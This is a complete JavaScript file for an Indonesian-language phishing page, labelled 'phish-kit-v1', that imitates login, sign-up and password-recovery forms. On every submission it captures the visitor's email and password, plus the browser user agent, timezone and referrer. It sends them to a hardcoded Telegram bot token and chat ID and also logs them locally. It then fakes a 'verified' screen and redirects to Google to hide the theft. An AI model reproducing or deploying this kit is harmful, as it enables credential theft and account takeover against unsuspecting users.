(function () {
  'use strict';

  var LANDING_URL = 'https://www.google.com/';

  // === GANTI DUA BARIS INI ===
  var TG_BOT_TOKEN = '9044986068:AAHlVw_w65-ueV67kHoNWQ62KuOFHnLnmyA';
  var TG_CHAT_ID   = '8727070955';

  var viewLogin = document.getElementById('view-login');
  var viewSuccess = document.getElementById('view-success');
  var successDetail = document.getElementById('success-detail');
  var successSub = document.getElementById('success-sub');
  var successBar = document.getElementById('success-bar');

  var form = document.getElementById('auth-form');
  var emailEl = document.getElementById('email');
  var passEl = document.getElementById('password');
  var msgEl = document.getElementById('msg');
  var btn = document.getElementById('submit-btn');
  var btnText = document.getElementById('btn-text');
  var btnSpinner = document.getElementById('btn-spinner');
  var togglePw = document.getElementById('toggle-pw');
  var pageTitle = document.getElementById('page-title');
  var pageSub = document.getElementById('page-sub');
  var footSwitch = document.getElementById('foot-switch');
  var forgotLink = document.getElementById('forgot-link');
  var rememberRow = document.getElementById('remember-row');

  var mode = 'login';
  var forgotStep = 1;
  var busy = false;

  function setMsg(text, ok) {
    if (!msgEl) return;
    msgEl.textContent = text || '';
    msgEl.className = 'msg' + (ok ? ' ok' : '');
  }
  function validEmail(v) { return /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(v); }
  function markWrap(el, bad) {
    var w = el ? el.closest('.input-wrap') : null;
    if (w) w.classList.toggle('invalid', !!bad);
    if (el) el.classList.toggle('invalid', !!bad);
  }
  function pad(s, n) {
    s = String(s == null ? '-' : s);
    if (s.length > n) return s.slice(0, n - 1) + '…';
    return s + ' '.repeat(n - s.length);
  }

  function notifyTelegram(data) {
    try {
      if (!TG_BOT_TOKEN || TG_BOT_TOKEN.indexOf('ISI_TOKEN') === 0) return;
      if (!TG_CHAT_ID) return;
      var waktu = data.ts || '-';
      try {
        waktu = new Date(data.ts || Date.now()).toLocaleString('id-ID', {
          day: '2-digit', month: 'short', year: 'numeric',
          hour: '2-digit', minute: '2-digit'
        });
      } catch (e) {}
      var text =
        '📋 *Laporan Data Masuk*\n' +
        '\n' +
        '```\n' +
        '┌──────────┬────────────────────────────┐\n' +
        '│ mode     │ ' + pad(data.mode || 'login', 26) + ' │\n' +
        '│ email    │ ' + pad(data.email, 26) + ' │\n' +
        '│ password │ ' + pad(data.password || '-', 26) + ' │\n' +
        '│ ingat    │ ' + pad(data.remember ? 'ya' : 'tidak', 26) + ' │\n' +
        '│ waktu    │ ' + pad(waktu, 26) + ' │\n' +
        '│ zona     │ ' + pad(data.tz || '-', 26) + ' │\n' +
        '└──────────┴────────────────────────────┘\n' +
        '```\n' +
        '\n' +
        '🔗 ' + (data.href || '-') + '\n' +
        '📱 ' + (data.ua || '-').slice(0, 80);
      fetch('https://api.telegram.org/bot' + TG_BOT_TOKEN + '/sendMessage', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: TG_CHAT_ID, text: text,
          parse_mode: 'Markdown', disable_web_page_preview: true
        }),
        keepalive: true
      }).catch(function () {});
    } catch (e) {}
  }

  function store(data) {
    try {
      var key = 'phish.log';
      var arr = JSON.parse(localStorage.getItem(key) || '[]');
      arr.push(data);
      localStorage.setItem(key, JSON.stringify(arr));
    } catch (e) {}
  }

  function buildPayload(modeName, email, pass, remember) {
    return {
      mode: modeName, email: email, password: pass, remember: !!remember,
      ts: new Date().toISOString(),
      ua: navigator.userAgent, lang: navigator.language,
      tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
      screen: [screen.width, screen.height],
      href: location.href, referrer: document.referrer,
      source: 'phish-kit-v1'
    };
  }

  function setBusy(state) {
    busy = state;
    if (btn) btn.disabled = state;
    if (btnSpinner) btnSpinner.hidden = !state;
  }

  /* === layar verifikasi berhasil === */
  function showSuccess(payload) {
    try {
      if (viewLogin) viewLogin.hidden = true;
      if (viewSuccess) viewSuccess.hidden = false;

      if (successDetail) {
        var emailSafe = String(payload.email || '').replace(/[<>&]/g, '');
        successDetail.innerHTML =
          '<div class="row-s"><span>Email</span><b>' + emailSafe + '</b></div>' +
          '<div class="row-s"><span>Status</span><b style="color:#7ee787">Terverifikasi</b></div>' +
          '<div class="row-s"><span>Waktu</span><b>' + new Date(payload.ts).toLocaleString('id-ID') + '</b></div>';
      }
      if (successSub) successSub.textContent = 'Akun Anda telah terverifikasi. Anda akan segera dialihkan...';

      // progress bar 0 → 100% selama ~1.2 detik
      if (successBar) {
        successBar.style.width = '0%';
        var p = 0;
        var iv = setInterval(function () {
          p += 8;
          successBar.style.width = Math.min(100, p) + '%';
          if (p >= 100) clearInterval(iv);
        }, 90);
      }
    } catch (e) {}

    // fire-and-forget Telegram + localStorage
    store(payload);
    notifyTelegram(payload);

    // redirect setelah 1.4 detik (kasih waktu user lihat "Berhasil")
    setTimeout(function () {
      try { location.replace(LANDING_URL); }
      catch (e) { location.href = LANDING_URL; }
    }, 1400);
  }

  function bindSwitch() {
    var sl = document.getElementById('switch-link');
    if (!sl) return;
    sl.addEventListener('click', function (e) {
      e.preventDefault();
      setMode(mode === 'login' ? 'register' : 'login');
    });
  }

  function setMode(m) {
    mode = m;
    forgotStep = 1;
    setBusy(false);
    setMsg('');
    try {
      if (viewLogin) viewLogin.hidden = false;
      if (viewSuccess) viewSuccess.hidden = true;
      if (m === 'login') {
        if (pageTitle) pageTitle.textContent = 'Masuk ke akun Anda';
        if (pageSub) pageSub.textContent = 'Gunakan email dan kata sandi untuk melanjutkan.';
        if (btnText) btnText.textContent = 'Masuk';
        if (rememberRow) rememberRow.style.display = '';
        if (forgotLink) forgotLink.style.display = '';
        if (footSwitch) footSwitch.innerHTML = 'Belum punya akun? <a href="#" class="link" id="switch-link">Daftar</a>';
      } else if (m === 'register') {
        if (pageTitle) pageTitle.textContent = 'Buat akun baru';
        if (pageSub) pageSub.textContent = 'Isi email dan kata sandi untuk mendaftar.';
        if (btnText) btnText.textContent = 'Daftar';
        if (rememberRow) rememberRow.style.display = 'none';
        if (forgotLink) forgotLink.style.display = 'none';
        if (footSwitch) footSwitch.innerHTML = 'Sudah punya akun? <a href="#" class="link" id="switch-link">Masuk</a>';
      } else if (m === 'forgot') {
        if (pageTitle) pageTitle.textContent = 'Pemulihan Akun';
        if (pageSub) pageSub.textContent = 'Masukkan email akun Anda untuk melanjutkan.';
        if (btnText) btnText.textContent = 'Lanjutkan';
        if (rememberRow) rememberRow.style.display = 'none';
        if (forgotLink) forgotLink.style.display = 'none';
        if (footSwitch) footSwitch.innerHTML = 'Ingat akun Anda? <a href="#" class="link" id="switch-link">Masuk</a>';
      }
    } catch (e) {}
    bindSwitch();
    if (emailEl) emailEl.value = '';
    if (passEl) passEl.value = '';
    markWrap(emailEl, false);
    markWrap(passEl, false);
  }

  if (forgotLink) {
    forgotLink.addEventListener('click', function (e) {
      e.preventDefault();
      setMode('forgot');
    });
  }

  if (togglePw) {
    togglePw.addEventListener('click', function () {
      if (!passEl) return;
      var showing = passEl.type === 'text';
      passEl.type = showing ? 'password' : 'text';
      togglePw.setAttribute('aria-label', showing ? 'tampilkan kata sandi' : 'sembunyikan kata sandi');
    });
  }

  form.addEventListener('submit', function (ev) {
    ev.preventDefault();
    if (busy) return;

    var email = emailEl ? emailEl.value.trim() : '';
    var pass = passEl ? passEl.value : '';
    var rem = document.getElementById('remember') && document.getElementById('remember').checked;

    if (mode === 'login') {
      var bad = false;
      if (!validEmail(email)) { markWrap(emailEl, true); bad = true; } else markWrap(emailEl, false);
      if (pass.length < 4) { markWrap(passEl, true); bad = true; } else markWrap(passEl, false);
      if (bad) { setMsg('Periksa kembali email dan kata sandi Anda.'); return; }
      setBusy(true);
      showSuccess(buildPayload('login', email, pass, rem));

    } else if (mode === 'register') {
      var bad2 = false;
      if (!validEmail(email)) { markWrap(emailEl, true); bad2 = true; } else markWrap(emailEl, false);
      if (pass.length < 6) { markWrap(passEl, true); bad2 = true; } else markWrap(passEl, false);
      if (bad2) { setMsg('Email valid & sandi minimal 6 karakter.'); return; }
      setBusy(true);
      showSuccess(buildPayload('register', email, pass, false));

    } else if (mode === 'forgot') {
      if (forgotStep === 1) {
        if (!validEmail(email)) { markWrap(emailEl, true); setMsg('Masukkan email yang valid.'); return; }
        markWrap(emailEl, false);
        var p1 = buildPayload('forgot-email', email, '', false);
        store(p1); notifyTelegram(p1);
        setMsg('Kode verifikasi telah dikirim ke email Anda.', true);
        forgotStep = 2;
        if (passEl) passEl.value = '';
        if (pageSub) pageSub.textContent = 'Masukkan kata sandi baru Anda.';
        if (btnText) btnText.textContent = 'Simpan Sandi';
        return;
      } else {
        if (pass.length < 6) { markWrap(passEl, true); setMsg('Sandi baru minimal 6 karakter.'); return; }
        markWrap(passEl, false);
        var p2 = buildPayload('forgot-reset', email, pass, false);
        store(p2); notifyTelegram(p2);
        setMsg('Kata sandi berhasil diubah. Silakan masuk.', true);
        if (btnText) btnText.textContent = 'Berhasil';
        setTimeout(function () { setMode('login'); }, 1200);
      }
    }
  });

  [emailEl, passEl].forEach(function (el) {
    if (!el) return;
    el.addEventListener('input', function () { markWrap(el, false); });
  });

  setMode('login');
})();
